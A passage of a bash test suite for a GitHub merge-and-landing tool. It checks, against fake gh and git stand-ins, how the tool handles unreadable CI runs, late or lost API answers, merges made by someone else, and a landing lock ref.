is "  …a newer run still running there: it counts, waited for" "$(ck_said)" "1||pending acme/parent#4 ${L:0:12}||acme/app#11"

fi   # section 15b
if section 15c; then
echo "15c. a merge reads GitHub's checks right: can't tell yet, more than one page"
# Can't tell yet: a count above the runs of both lists. Before the first merge it holds everything back
ck_world k13 app; ctl set acme/app runs_extra 1; ck_go
is "15. can't tell yet on the member: nothing merged, waited for as a running check" "$(ck_said); $(ck_err)" \
  "1||pending acme/app#11 $(ck_h app)||; XX-5: GitHub can't tell yet what acme/app#11's CI reads on $(ck_h app) (ci.yml): merge again once it can (user.sh merge XX-5)"
contract_is repos-merge merge-ci-untold "$(printf '%s\n' "$OUT" | ck_sub | sed "s/^entry=$ck_n /entry=14 /")"
ctl set acme/app runs_extra ""; ck_go
is "  …once it can: the member merges" "$(ck_merges)" "acme/app#11"
ck_world k14 app; setenv JST_CI_REQUIRED "contracts.yml lint.yml app:ci.yml"; ctl run acme/parent "$H4" contracts.yml completed success
ctl run acme/parent "$H4" lint.yml completed success; ctl set acme/parent runs_extra 1; ck_go
is "15. can't tell yet on the workspace's head: the members are held back too" "$(ck_said)" "1||pending acme/parent#4 ${H4:0:12}||"
ck_next; is "  …the member is held although its own check is green" "$NX $(ck_ci app) $(ck_ci .)" "approved merge user green pending"
ck_world k15 app; ctl set acme/parent runs_count 1; ctl set acme/parent runs_extra ""
python3 - "$FAKE_STATE/gh.json" <<'PY'
import json, sys   # "GitHub" lost the workspace's run from both lists: only its count is left
st = json.load(open(sys.argv[1])); st["runs"] = {k: v for k, v in st["runs"].items() if not k.startswith("acme/parent@")}
json.dump(st, open(sys.argv[1], "w"))
PY
ck_go; is "15. can't tell yet on the declared check alone: it is judged after the merge anyway, so the members go" "$(ck_merges)" "acme/app#11"
ck_world k16 app server; ctl set acme/server runs_extra 1; ck_go
is "15. can't tell yet on the second member: the first isn't merged either" "$(ck_said)" "1||pending acme/server#7 $(ck_h server)||"
# A workspace check still running, not a declared one: the members aren't held back (as before)
ck_world k17 app; setenv JST_CI_REQUIRED "contracts.yml lint.yml app:ci.yml"; ctl run acme/parent "$H4" contracts.yml completed success
ctl run acme/parent "$H4" lint.yml in_progress; ck_go
is "15. another workspace check still running: the members merge, as before" "$(ck_merges)" "acme/app#11"

# A read that fails, or can't be complete: unknown, nothing merged
for f in filtered plain; do
  ck_world "k19$f" app; ctl run acme/app "$(tip app "$B5")" ci.yml completed success; [ "$f" = filtered ] || ctl set acme/app runs_extra 1
  ctl set acme/app runs_fail "$f"; ck_go
  is "15. the $f list can't be read: unknown, nothing merged" "$(field "$OUT" exit) $(ck_merges); $(ck_err | grep -c 'Bad Gateway')" "4 ; 1"
done
ck_world k24 app; ctl run acme/parent "$H4" contracts.yml completed success; ctl set acme/app runs_fail garbled; ck_go   # it
# read as no word at all before JSW-178, and nothing held the merge
is "15. an answer that is no list of runs: unknown, nothing merged" "$(field "$OUT" exit) $(ck_merges); $(ck_err | grep -c 'answered no list of runs')" "4 ; 1"
ck_world k20 app; HA=$(tip app "$B5")
python3 - "$FAKE_STATE/gh.json" "acme/app@$HA" <<'PY'
import json, sys   # 101 runs of this head, all green: one page can't hold them
st = json.load(open(sys.argv[1])); one = st["runs"][sys.argv[2]][0]
st["runs"][sys.argv[2]] = [{**one, "id": 1000 + i, "run_number": i + 1} for i in range(101)]
json.dump(st, open(sys.argv[1], "w"))
PY
reads; ck_go
is "15. 101 runs on a full page: more than one page, unknown, nothing merged" "$(field "$OUT" exit) $(ck_merges); $(ck_err | grep -c 'more than one page'); $(count 'gh acme/app all-runs')" "4 ; 1; 0"

fi   # section 15c
if section 15d; then
echo "15d. a merge reads GitHub's checks right: two landings, a check that never started"
# Two landings: the second moves a pointer the first one moved, the lander takes the base in, the check is judged there
ck_world k21 app; B6=feature/XX-6-the-next; ctl issue XX-6 Task "The next"
push_change app "$B6" fix6.txt fix >/dev/null; ctl pr acme/app 12 "$B6" development; ck_okd "$(tip app "$B6")"; ctl run acme/app "$(tip app "$B6")" ci.yml completed success
push_change parent "$B6" root6.txt r >/dev/null; ctl pr acme/parent 6 "$B6" development; ck_okd "$(tip parent "$B6")"; ctl run acme/parent "$(tip parent "$B6")" contracts.yml completed failure
ck_go; CK_KEY=XX-6 ck_go; L6=$(tip parent "$B6")
is "15. two landings: both members merged, each landing PR waits on its own new head" "$(ck_said)" "1||pending acme/parent#6 ${L6:0:12}|acme/parent#6 contracts.yml|acme/app#11 acme/app#12"
ctl run acme/parent "$(tip parent "$B5")" contracts.yml completed success; ck_go
is "  …the first lands" "$(ck_said)" "0|merged|||acme/app#11 acme/app#12 acme/parent#4"
ctl run acme/parent "$L6" contracts.yml completed success; CK_KEY=XX-6 ck_go; N6=$(tip parent "$B6")
is "  …the second: the lander takes the base in, and the green of the commit before isn't used for the new one" \
  "$(ck_said); $([ "$N6" != "$L6" ] && echo a-new-head)" "1||pending acme/parent#6 ${N6:0:12}|acme/parent#6 contracts.yml|acme/app#11 acme/app#12 acme/parent#4; a-new-head"
ctl run acme/parent "$N6" contracts.yml completed success; CK_KEY=XX-6 ck_go
is "  …green there: it lands" "$(ck_said)" "0|merged|||acme/app#11 acme/app#12 acme/parent#4 acme/parent#6"

# Not started: a required workflow with no run in either list
ck_world k18 app; setenv JST_CI_REQUIRED "contracts.yml app:ci.yml app:lint.yml"; ck_go
is "15. a member's required check that never started: waited for, named" "$(ck_said); $(ck_err)" \
  "1||pending acme/app#11 $(ck_h app)|acme/app#11 lint.yml|; XX-5: acme/app#11's CI hasn't started on $(ck_h app) (lint.yml): merge again once it passes; if it doesn't start within a few minutes, close the pull request on GitHub and open it again: the approval stays on the commit (user.sh merge XX-5)"
fi   # section 15d

# --- 16. answers of GitHub's that come late, or not at all (JSW-179, items 1241 and 1249; stories-spec.md §10, §12) -----
# A call ended by its time limit may have been done all the same, and a merge can't be undone: every case reads what
# "GitHub" merged, never the answer alone, and counts each merge once. The stand-ins answer late (late.sh, above).
late() { printf '%s|%s|%s\n' "$1" "$2" "$3" >> "$FAKE_STATE/late"; }   # late <how> <times> <glob>
late_off() { rm -f "$FAKE_STATE/late"; }
late_now() { sh "$FAKE_STATE/later" >/dev/null 2>&1; rm -f "$FAKE_STATE/later"; }   # what came late arrives now
late_hits() { grep -c . "$FAKE_STATE/late.log" 2>/dev/null || true; }
# lt_world <world> <member…> — XX-5 approved and green, no check of the workspace's own to wait for: one call lands it all
lt_world() { ck_world "$@"; setenv JST_CI_REQUIRED "app:ci.yml server:ci.yml"; setenv JST_CI_AFTER_LAND ""; }
lt_said() { printf '%s|%s|%s|%s' "$(field "$OUT" exit)" "$(field "$OUT" state)" "$(field "$OUT" unanswered)" "$(ck_merges)"; }
lt_locks() { git --git-dir "$R/parent.git" for-each-ref --format='%(refname:lstrip=3)' refs/jsw/lock | paste -sd' ' -; }
lt_lock() {   # lt_lock <name> <holder> <age in s> [<hold>] [<held age>] — somebody's lock on origin, put there directly
  local now; now=$(date +%s)
  local m; m=$(printf 'jsw lock %s\nholder=%s\nsince=%s' "$1" "$2" "$((now - $3))")
  [ -z "${4:-}" ] || m=$(printf '%s\nhold=%s' "$m" "$4"); [ -z "${5:-}" ] || m=$(printf '%s\nheld=%s' "$m" "$((now - $5))")
  git --git-dir "$R/parent.git" update-ref "refs/jsw/lock/$1" "$(git --git-dir "$R/parent.git" commit-tree "$(git --git-dir "$R/parent.git" mktree </dev/null)" -m "$m")"; }
NOANS="no answer from GitHub in 30 s"

if section 16; then
echo "16. late answers: the reads and the merge itself"
# 29 December, landings 153 to 156: the first fetches pass the time limit, a later one works
lt_world l1 app; late lost 1 'git * fetch *'; ck_go
is "16. 29 December: the workspace's fetch gets no answer: unknown, nothing merged, said with the repository" "$(lt_said); $(ck_err)" \
  "4|||; fetch failed: $NOANS (acme/parent): this call merged nothing, run it again"
contract_is repos-merge merge-unread "$(printf '%s\n' "$OUT" | ck_sub | sed "s/^entry=$ck_n /entry=17 /")"
late lost 1 'git -C */app *fetch *'; ck_go
is "  …a member's the same" "$(lt_said); $(ck_err)" "4|||; fetch failed: $NOANS (acme/app): this call merged nothing, run it again"
late lost 1 'gh api graphql *'; ck_go
is "  …the read of the pull requests" "$(lt_said); $(ck_err)" "4|||; GitHub: $NOANS (acme/parent): this call merged nothing, run it again"
late lost 1 'gh api repos/acme/app/actions/runs?head_sha*'; ck_go
is "  …the read of the checks" "$(lt_said); $(ck_err | grep -c "$NOANS (acme/app)")" "4|||; 1"
ck_go; is "  …asked again once GitHub answers: one merge of each, all landed" "$(lt_said)" "0|merged||acme/app#11 acme/parent#4"

# Any other failure keeps its own words, the repository named
lt_world l2 app; OUT=$(FAKE_GIT_FAIL="*/app *fetch *" rpo "$MAIN" next XX-5 --role reviewer)
is "16. any other failed fetch: git's own words, the repository named" "$(field "$OUT" reason)" "fetch failed: fatal: injected (acme/app)"

# The list of the newest runs answering nothing, with no error, is no "no runs" (JSW-178's reviewer)
lt_world l3 app; setenv JST_CI_REQUIRED "contracts.yml lint.yml app:ci.yml"; ctl run acme/parent "$H4" contracts.yml completed success
late blank 1 'gh api repos/acme/parent/actions/runs?per_page*'; ck_go
is "16. the list of the newest runs answers nothing, exit 0: unknown, nothing merged" "$(lt_said); $(ck_err | grep -c 'answered no list of runs')" "4|||; 1"

# A merge whose answer is lost
lt_world l4 app; late done 1 'gh pr merge 11 *'; ck_go
is "16. the member's merge went through, its answer didn't: told as merged once, never made again, all landed" \
  "$(lt_said); $(printf '%s\n' "$OUT" | grep -c '^merged=app acme/app#11 [0-9a-f]\{12\}$')" "0|merged||acme/app#11 acme/parent#4; 1"
lt_world l5 app; HA=$(ck_h app); late lost 1 'gh pr merge 11 *'; ck_go
is "16. the member's merge got no answer and GitHub doesn't show it: can't tell, never refused" \
  "$(lt_said); $(ck_err)" "4||merge acme/app#11 $HA|; acme/app#11: $NOANS (acme/app), and GitHub doesn't show it as merged: it may still go through, run it again"
contract_is repos-merge merge-unanswered "$(printf '%s\n' "$OUT" | ck_sub | sed "s/^entry=$ck_n /entry=15 /; s/$HA/0123456789ab/g")"
ck_go; is "  …it hadn't: the next call makes it, once" "$(lt_said)" "0|merged||acme/app#11 acme/parent#4"
lt_world l6 app; late later 1 'gh pr merge 11 *'; ck_go; S=$(lt_said); late_now; ck_go
is "16. …it goes through after the call has ended: the next call reads it merged and never merges it again" \
  "$S; $(lt_said); $(printf '%s\n' "$OUT" | grep -c '^merged=app')" "4||merge acme/app#11 $(git --git-dir "$R/app.git" rev-parse "$B5" | cut -c1-12)|; 0|merged||acme/app#11 acme/parent#4; 0"
lt_world l7 app; H0=$(ck_h app); late later 1 'gh pr merge 11 *'; ck_go; push_change app "$B5" fix5.txt moved >/dev/null; late_now; ck_go
is "16. …the head moves between the two calls: refused, the late merge too, nothing merged" "$(lt_said); $(ck_err | grep -c "no jsw/review success covers acme/app#11's head $(ck_h app)")" "1|||; 1"
lt_world l8 app; late lost 1 'gh pr merge 11 *'; ck_go; ctl run acme/app "$(tip app "$B5")" ci.yml completed failure; ck_go
is "16. …a check turns red between the two calls: refused with its name, nothing merged" "$(lt_said); $(ck_err | grep -c 'CI is red on app#11 (ci.yml)')" "1|||; 1"
lt_world l9 app; late lost 1 'gh pr merge 11 *'; ck_go; ctl status "$(tip app "$B5")" jsw/review failure "v1 changes requested · reviewer · run app:2"; ck_go
is "16. …the approval is taken back between the two calls: refused, nothing merged" "$(lt_said)" "1|||"
lt_world l10 app; late done502 1 'gh pr merge 11 *'; late 502 1 'gh pr merge 4 *'; H4L=""; ck_go; H4L=$(ck_h parent)
is "16. a gateway's error is no answer: done, it is told as merged; not done, it is unknown" "$(lt_said); $(field "$OUT" landed)" \
  "4||merge acme/parent#4 $H4L|acme/app#11; $H4L"
ck_go; is "  …the next call merges what is left, once" "$(lt_said)" "0|merged||acme/app#11 acme/parent#4"
lt_world l11 app; late refused 1 'gh pr merge 11 *'; ck_go
is "16. GitHub's own no: refused, with its words" "$(lt_said); $(ck_err)" \
  "1|||; acme/app#11: GitHub refused the merge (gh: Resource not accessible by personal access token (HTTP 403) (acme/app))"
lt_world l12 app; late done 1 'gh pr merge 11 *'; late lost 1 'gh api repos/acme/app/pulls/11 *'; ck_go
is "16. the merge and the read after it both unanswered: unknown, named" "$(field "$OUT" exit) $(field "$OUT" unanswered) $(ck_merges)" "4 merge acme/app#11 $(git --git-dir "$R/app.git" rev-parse "$B5" | cut -c1-12) acme/app#11"
ck_go; is "  …the next call goes on from what GitHub has" "$(lt_said)" "0|merged||acme/app#11 acme/parent#4"

# GitHub never answers again after the first merge: what is known to have merged, never "nothing done"
lt_world l13 app; FAKE_GIT_MERGED=1; export FAKE_GIT_MERGED; ck_go; S=$(lt_said); E=$(ck_err); ck_go; unset FAKE_GIT_MERGED; E2=$(ck_err)
is "16. every read fails once the member has merged: said both times, never 'nothing done' where it merged" \
  "$S; $(printf '%s' "$E" | grep -c 'acme/app#11 merged'); $(printf '%s\n%s' "$E" "$E2" | grep -c 'nothing done')" "4|||acme/app#11; 1; 0"
is "  …the second call knows only of itself, and says so" "$(lt_said); $(printf '%s' "$E2" | sed 's/^.*): //')" "4|||acme/app#11; this call merged nothing, run it again"
fi   # section 16

if section 16f; then
echo "16f. late answers: whose the merge is"
# Merged meanwhile, by somebody else and on another commit: never told as this call's; it goes on with the rest, as after
# any member merged by hand
lt_world v1 app; HA=$(ck_h app); H0=$(tip app "$B5")
# lt_does <commands> — what a person does on GitHub meanwhile, as a script the stand-in for gh runs (late meanwhile, late before)
lt_does() { { declare -f push_change ctl; printf "LAB='%s' R='%s' FAKES='%s' B5='%s'\n%s\n" "$LAB" "$R" "$FAKES" "$B5" "$1"; } > "$FAKE_STATE/meanwhile"; }
lt_other() { field "$OUT" other; }
lt_viewer() { python3 -c "import json; print(json.load(open('$FAKE_STATE/gh.json'))['viewer'])"; }   # this very account
lt_does 'push_change app "$B5" fix5.txt byhand; ctl merge acme/app 11'
late meanwhile 1 'gh pr merge 11 *'; ck_go
is "16. merged by hand on another commit while the answer was awaited: not this call's, the head it asked for never merged by it" \
  "$([ "$(tip app "$B5")" != "$H0" ] && echo moved) $(printf '%s\n' "$OUT" | grep -c '^merged=app\|^unanswered=merge acme/app'); $(ck_merges)" "moved 0; acme/parent#4"
is "  …and whose it is, on which commit, is said" "$(lt_other)" "app acme/app#11 $(ck_h app) ada"

# The same between the read and the merge call, which then ends well: gh compares no commit on a merged pull request. Only
# GitHub's record of it says whose the merge is
lt_world v8 app; HA=$(ck_h app); lt_does 'push_change app "$B5" fix5.txt byhand; ctl merge acme/app 11'
late before 1 'gh pr merge 11 *'; ck_go
is "16. merged by hand on another commit just before the merge call, which ends well: told as whose it is, never as this call's" \
  "$([ "$(ck_h app)" != "$HA" ] && echo moved) $(printf '%s\n' "$OUT" | grep -c '^merged=app\|^unanswered='); $(lt_other); $(lt_said)" \
  "moved 0; app acme/app#11 $(ck_h app) ada; 0|merged||acme/parent#4"
contract_is repos-merge merge-other "$(printf '%s\n' "$OUT" | ck_sub | sed "s/^entry=$ck_n /entry=18 /; s|^\(merged=. acme/parent#4\) .*|\1 456789abcdef|")"
lt_world v9 app; HA=$(ck_h app); lt_does 'ctl merge acme/app 11'; late before 1 'gh pr merge 11 *'; ck_go
is "16. …on the very commit, by a person: theirs too, by GitHub's name for who merged" \
  "$(printf '%s\n' "$OUT" | grep -c '^merged=app'); $(lt_other); $(lt_said)" "0; app acme/app#11 $HA ada; 0|merged||acme/parent#4"
lt_world v14 app; HA=$(ck_h app); lt_does "push_change app '$B5' fix5.txt byhand; ctl merge acme/app 11 $(lt_viewer)"; late before 1 'gh pr merge 11 *'; ck_go
is "16. …on another commit, by this very account: not this call's either, the commit alone tells" \
  "$([ "$(ck_h app)" != "$HA" ] && echo moved) $(printf '%s\n' "$OUT" | grep -c '^merged=app'); $(lt_other); $(lt_said)" \
  "moved 0; app acme/app#11 $(ck_h app) $(lt_viewer); 0|merged||acme/parent#4"
lt_world v10 app; lt_does "ctl merge acme/app 11 $(lt_viewer)"; late before 1 'gh pr merge 11 *'; ck_go
is "16. …on the very commit, by this account (an earlier call's, come late): told as merged" \
  "$(printf '%s\n' "$OUT" | grep -c '^merged=app acme/app#11 [0-9a-f]\{12\}$') $(lt_other); $(lt_said | cut -d'|' -f1,2)" "1 ; 0|merged"
lt_world v11 app; HA=$(ck_h app); late lost 1 'gh api repos/acme/app/pulls/11 *'; ck_go
is "16. the merge call ends well, and GitHub's record can't be read after it: unknown, named, never told as merged" \
  "$(lt_said); $(printf '%s\n' "$OUT" | grep -c '^merged=')" "4||merge acme/app#11 $HA|acme/app#11; 0"
ck_go; is "  …the next call goes on from what GitHub has, and merges it no more" "$(lt_said)" "0|merged||acme/app#11 acme/parent#4"
lt_world v12 app; HA=$(ck_h app); lt_does 'push_change app "$B5" fix5.txt moved'; late meanwhile 1 'gh pr merge 11 *'; ck_go
is "16. the head moves while the answer is awaited: the merge asked for can't go through any more, so nothing is left unanswered" \
  "$(lt_said); $(ck_err | grep -c "no jsw/review success covers acme/app#11's head $(ck_h app)"); $(ck_err | grep -c 'may still go through')" "1|||; 1; 0"

fi   # section 16f

if section 16g; then
echo "16g. late answers: what counts as GitHub's own no"
# GitHub is merging it already: a second try before the first has ended is told so. No "no": asked again
lt_world v13 app; HA=$(ck_h app); printf 'GraphQL: Merge already in progress (mergePullRequest)\n' > "$FAKE_STATE/late.says"; late said 1 'gh pr merge 11 *'; ck_go
is "16. «Merge already in progress»: can't tell yet, never refused" "$(lt_said); $(ck_err | grep -c 'GitHub is merging it already .*it may still go through')" "4||merge acme/app#11 $HA|; 1"
ck_go; is "  …and the next call lands it, once" "$(lt_said)" "0|merged||acme/app#11 acme/parent#4"

# An answer that is lost in words nobody listed: "refused" is said only of GitHub's own no
i=0
for x in 'Post "https://api.github.com/graphql": http2: server sent GOAWAY and closed the connection; LastStreamID=1999, ErrCode=NO_ERROR, debug=""' \
         'Post "https://api.github.com/graphql": write tcp 10.0.0.2:51234->140.82.121.6:443: write: broken pipe' \
         'gh: Request Timeout (HTTP 408)' 'something nobody has listed yet'; do
  i=$((i + 1)); lt_world "v2$i" app; HA=$(ck_h app); printf '%s\n' "$x" > "$FAKE_STATE/late.says"; late said 1 'gh pr merge 11 *'; ck_go
  is "16. the merge's answer lost, in the words «${x:0:60}»: can't tell, never refused" "$(lt_said); $(ck_err | grep -c 'refused')" "4||merge acme/app#11 $HA|; 0"
done
ck_go; is "  …and the next call makes it, once" "$(lt_said)" "0|merged||acme/app#11 acme/parent#4"
lt_world v3 app; HA=$(ck_h app); late killed 1 'gh pr merge 11 *'; ck_go
is "16. gh killed on the way, without a word: can't tell" "$(lt_said); $(ck_err | grep -c 'refused')" "4||merge acme/app#11 $HA|; 0"
i=0
for x in 'GraphQL: Base branch was modified. Review and try the merge again. (mergePullRequest)' \
         'X Pull request acme/app#11 is not mergeable: the base branch policy prohibits the merge.' \
         'non-200 OK status code: 403 Forbidden body: "{\"message\":\"Forbidden\"}"' 'non-200 OK status code: 401 Unauthorized body: ""'; do
  i=$((i + 1)); lt_world "v5$i" app; printf '%s\n' "$x" > "$FAKE_STATE/late.says"; late said 1 'gh pr merge 11 *'; ck_go
  is "16. GitHub's own no, «${x:0:60}»: refused" "$(lt_said); $(ck_err | grep -c 'GitHub refused the merge')" "1|||; 1"
done
i=0; lt_world v6 app; late refused 1 'gh pr merge 11 *'; late lost 1 'gh api repos/acme/app/pulls/11 *'; ck_go
is "16. GitHub's own no, and the pull request can't be read after it: unknown, but no merge of this call's is left unanswered" \
  "$(lt_said); $(ck_err | grep -c 'GitHub refused the merge .*, and whether it has merged meanwhile')" "4|||; 1"
ck_go; is "  …the next call merges it, once" "$(lt_said)" "0|merged||acme/app#11 acme/parent#4"
lt_world v7 app; printf 'jst-gh: GITHUB_PAT_TOKEN is unset\n' > "$FAKE_STATE/late.says"; late said 1 'gh pr merge 11 *'; ck_go
is "16. gh.sh's own refusal: GitHub was never asked, and that is said" "$(lt_said); $(ck_err)" "1|||; acme/app#11: the merge wasn't asked for (jst-gh: GITHUB_PAT_TOKEN is unset (acme/app))"

# The words themselves (machine/fetch.sh), as gh, git, curl and ssh write them: an answer lost on the way, or GitHub's own no
gh_reads() { bash -c '. "$1"; if github_no "$2"; then echo no; elif github_lost "$2"; then echo lost; else echo neither; fi' _ "$P/machine/fetch.sh" "$1"; }
bad=""; n=0
while IFS='|' read -r want x; do
  [ -n "$want" ] || continue
  n=$((n + 1)); got=$(gh_reads "$x"); [ "$got" = "$want" ] || bad="$bad$x: $got, not $want; "
done <<'E'
lost|HTTP 502: 502 Bad Gateway (https://api.github.com/graphql)
lost|gh: Request Timeout (HTTP 408)
lost|GraphQL: Something went wrong while executing your query. This may be the result of a timeout
lost|non-200 OK status code: 502 Bad Gateway body: "<html>"
lost|non-200 OK status code: 408 Request Timeout body: ""
lost|Post "https://api.github.com/graphql": http2: server sent GOAWAY and closed the connection; LastStreamID=1999, ErrCode=NO_ERROR
lost|Post "https://api.github.com/graphql": http2: client connection lost
lost|Post "https://api.github.com/graphql": write: broken pipe
lost|Post "https://api.github.com/graphql": stream error: stream ID 3; INTERNAL_ERROR; received from peer
lost|Post "https://api.github.com/graphql": net/http: request canceled (Client.Timeout exceeded while awaiting headers)
lost|Post "https://api.github.com/graphql": use of closed network connection
lost|Get "https://api.github.com/": dial tcp: lookup api.github.com: Temporary failure in name resolution
lost|Get "https://api.github.com/": dial tcp 140.82.121.6:443: connect: network is unreachable
lost|unexpected end of JSON input
lost|error: RPC failed; curl 92 HTTP/2 stream 5 was not closed cleanly: CANCEL (err 8)
lost|error: RPC failed; curl 56 GnuTLS recv error (-54): Error in the pull function.
lost|fatal: unable to access 'https://github.com/a/b.git/': OpenSSL SSL_read: Connection was reset, errno 10054
lost|fatal: unable to access 'https://github.com/a/b.git/': Empty reply from server
lost|fatal: unable to access 'https://github.com/a/b.git/': The requested URL returned error: 503
lost|client_loop: send disconnect: Broken pipe
lost|kex_exchange_identification: Connection closed by remote host
lost|Connection to github.com closed by remote host.
lost|ssh: connect to host github.com port 22: No route to host
no|GraphQL: Base branch was modified. Review and try the merge again. (mergePullRequest)
no|GraphQL: Pull Request is not mergeable (mergePullRequest)
no|X Pull request acme/app#11 is not mergeable: the base branch policy prohibits the merge.
no|gh: Resource not accessible by personal access token (HTTP 403)
no|gh: Validation Failed (HTTP 422)
no|error: RPC failed; HTTP 403 curl 22 The requested URL returned error: 403
no|error: RPC failed; HTTP 413 curl 22 The requested URL returned error: 413
neither|! [rejected] development -> development (stale info)
no|non-200 OK status code: 403 Forbidden body: "{}"
no|non-200 OK status code: 401 Unauthorized body: ""
no|remote: Permission to acme/app.git denied to somebody.
no|ERROR: Permission to acme/app.git denied to somebody.
no|git@github.com: Permission denied (publickey).
no|remote: Write access to repository not granted.
no|fatal: Authentication failed for 'https://github.com/acme/app.git/'
no|! [remote rejected] HEAD -> refs/jsw/lock/landing (pre-receive hook declined)
no|! [remote rejected] HEAD -> refs/jsw/lock/landing (push declined due to repository rule violations)
neither|! [remote rejected] HEAD -> refs/jsw/lock/landing (cannot lock ref 'refs/jsw/lock/landing': reference already exists)
neither|GraphQL: Merge already in progress (mergePullRequest)
neither|error: cannot open '.git/FETCH_HEAD': Permission denied
E
is "16. what gh, git, curl and ssh say: an answer lost, or GitHub's own no ($n of them)" "$bad" ""
# The lander's push goes by the same words: lost each time it is unknown, never refused; GitHub's no is a refusal
i=0
for x in killed 'client_loop: send disconnect: Broken pipe' 'error: RPC failed; HTTP 403 curl 22 The requested URL returned error: 403'; do
  i=$((i + 1)); lt_world "v4$i" app; how=said; [ "$x" != killed ] || how=killed; printf '%s\n' "$x" > "$FAKE_STATE/late.says"
  late "$how" 9 'git * push *:refs/heads/feature/XX-5*'; ck_go
  is "16. the lander's push, each time «${x:0:50}»" "$(field "$OUT" exit) $(ck_merges)" "$(case "$x" in *403) echo 1 ;; *) echo 4 ;; esac) acme/app#11"
done
fi   # section 16g

if section 16b; then
echo "16b. late answers: the lock"
# One's own is one's own
lt_world m1 app; late done 1 'git * push *refs/jsw/lock/landing*'; ck_go
is "16b. the lock was taken, its answer lost: it is this call's own, and all lands" "$(lt_said); $(lt_locks)" "0|merged||acme/app#11 acme/parent#4; "
lt_world m2 app; late lost 1 'git * push *refs/jsw/lock/landing*'; ck_go
is "16b. no answer about the lock, and none there: can't tell, nothing merged" "$(lt_said); $(ck_err)" \
  "4|||; whether refs/jsw/lock/landing was taken isn't known: $NOANS (acme/parent): this call merged nothing, run it again"
ck_go; is "  …asked again: it lands" "$(lt_said)" "0|merged||acme/app#11 acme/parent#4"
lt_world m8 app; printf 'ERROR: Permission to acme/parent.git denied to bot.\nfatal: Could not read from remote repository.\n' > "$FAKE_STATE/late.says"
late said 9 'git * push *refs/jsw/lock/landing*'; ck_go
is "16b. no right to push the lock: refused at once, in GitHub's words, nothing merged" "$(lt_said); $(ck_err)" \
  "1|||; GitHub refused the lock on landing (ERROR: Permission to acme/parent.git denied to bot. (acme/parent))"
late lost 1 'git * ls-remote *refs/jsw/lock/landing*'; ck_go
is "  …and when who holds it can't be read either: asking again would change nothing" "$(lt_said)" "1|||"
late_off; lt_lock landing "landing 163 (pc)" 5; late said 9 'git * push *refs/jsw/lock/landing*'; ck_go
is "  …somebody else's lock is named all the same" "$(lt_said); $(ck_err | sed 's/ since .*//')" "1|||; landing is locked by landing 163 (pc)"
lt_lock landing "landing 163 (pc)" 700; ck_go
is "  …a stale one that may not be taken over: refused too" "$(lt_said); $(ck_err | grep -c 'GitHub refused the lock on landing')" "1|||; 1"
lt_world m3 app; late done 1 'git * push *refs/jsw/lock/landing*'; late lost 1 'git * ls-remote *refs/jsw/lock/landing*'
CK_HOLDER="landing 163 (pc)" ck_go; S="$(lt_said); $(lt_locks)"; CK_HOLDER="landing 163 (pc)" ck_go
is "16b. it can't be read back either: can't tell; the same landing's next call takes its own lock over at once" "$S; $(lt_said); $(lt_locks)" \
  "4|||; landing; 0|merged||acme/app#11 acme/parent#4; "
lt_world m4 app; late lost 1 'git * push * origin :refs/jsw/lock/landing *'; late lost 1 'gh pr merge 11 *'
CK_HOLDER="landing 163 (pc)" ck_go; S="$(lt_said | cut -d'|' -f1); $(lt_locks)"
CK_HOLDER="landing 164 (pc)" ck_go
is "16b. a lock whose release got no answer stays, and refuses another landing, naming its holder" \
  "$S; $(lt_said); $(ck_err | sed 's/ since .*//')" "4; landing; 1|||; landing is locked by landing 163 (pc)"
ck_go; is "  …and one with no name" "$(lt_said); $(ck_err | sed 's/ since .*//')" "1|||; landing is locked by landing 163 (pc)"
CK_HOLDER="landing 163 (pc)" ck_go
is "  …the landing that left it takes it over at once" "$(lt_said); $(lt_locks)" "0|merged||acme/app#11 acme/parent#4; "
lt_world m5 app; lt_lock landing "run 5" 5; CK_HOLDER="run 5" ck_go
is "16b. a name that isn't a landing's takes nothing over: only a landing never has two calls at a time" "$(lt_said); $(ck_err | sed 's/ since .*//')" "1|||; landing is locked by run 5"
lt_lock landing "landing 163 (pc)" 5; late later 1 'git * push *refs/jsw/lock/landing*'; CK_HOLDER="landing 164 (pc)" ck_go
is "16b. no answer, and somebody else holds it: refused, as ever" "$(lt_said); $(ck_err | sed 's/ since .*//')" "1|||; landing is locked by landing 163 (pc)"
late_now; is "  …and what comes late takes nothing from its holder" "$(git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/lock/landing | sed -n 's/^holder=//p')" "landing 163 (pc)"
lt_lock landing "landing 163 (pc)" 700; late done 1 'git * push * --force-with-lease=refs/jsw/lock/landing:[0-9a-f]*'; CK_HOLDER="landing 164 (pc)" ck_go
is "16b. a stale lock taken over, the answer lost: its own, and all lands" "$(lt_said); $(lt_locks)" "0|merged||acme/app#11 acme/parent#4; "

# Two landings of two issues: the lock is one's, whatever comes late
lt_world m6 app; late later 1 'git * push *refs/jsw/lock/landing*'; CK_HOLDER="landing 163 (pc)" ck_go; S=$(lt_said); late_now
CK_HOLDER="landing 164 (pc)" ck_go
is "16b. a lock that comes late, after its call ended: it holds others off as its landing's" "$S; $(lt_locks); $(lt_said)" "4|||; landing; 1|||"
CK_HOLDER="landing 163 (pc)" ck_go; is "  …and that landing goes on with it" "$(lt_said); $(lt_locks)" "0|merged||acme/app#11 acme/parent#4; "

# lock.sh's own answers, a story's hold included
lt_mlock() { (cd "$MAIN" && JSW_HOLDER="$1" MAIN="$MAIN" bash -c 'SC_DIR="$1"; . "$SC_DIR/_jst_root.sh"; . "$SC_DIR/_jst_config.sh"; ROOT=$MAIN; ERRF=$(mktemp); cfg() { :; }
    . "$SC_DIR/machine/lock.sh"; MLOCK_HOLD_FOR="$2"; shift 2; "$@"; rc=$?; echo "$rc $MLOCK_ERR"; rm -f "$ERRF"' _ "$P" "$2" "${@:3}") 2>/dev/null; }
lt_holds() { git --git-dir "$R/parent.git" log -1 --format=%B refs/jsw/lock/landing 2>/dev/null | sed -n 's/^hold=//p'; }
lt_world m7 app; lt_lock landing "landing 163 (pc)" 5 XX-40 100; late lost 1 'git * fetch * +refs/jsw/lock/landing:*'
is "16b. somebody's lock whose holder can't be read: can't tell" "$(lt_mlock "landing 164 (pc)" XX-40 mlock_take landing)" \
  "4 landing is locked (refs/jsw/lock/landing), and who holds it can't be read ($NOANS (main))"
is "16b. a story's own landing busy under its hold: another landing of the story is refused" "$(lt_mlock "landing 164 (pc)" XX-40 mlock_take landing | sed 's/ since .*//')" "1 landing is locked by landing 163 (pc)"
is "  …the same landing takes it over, the hold kept" "$(lt_mlock "landing 163 (pc)" XX-40 mlock_take landing); $(lt_holds)" "0 ; XX-40"
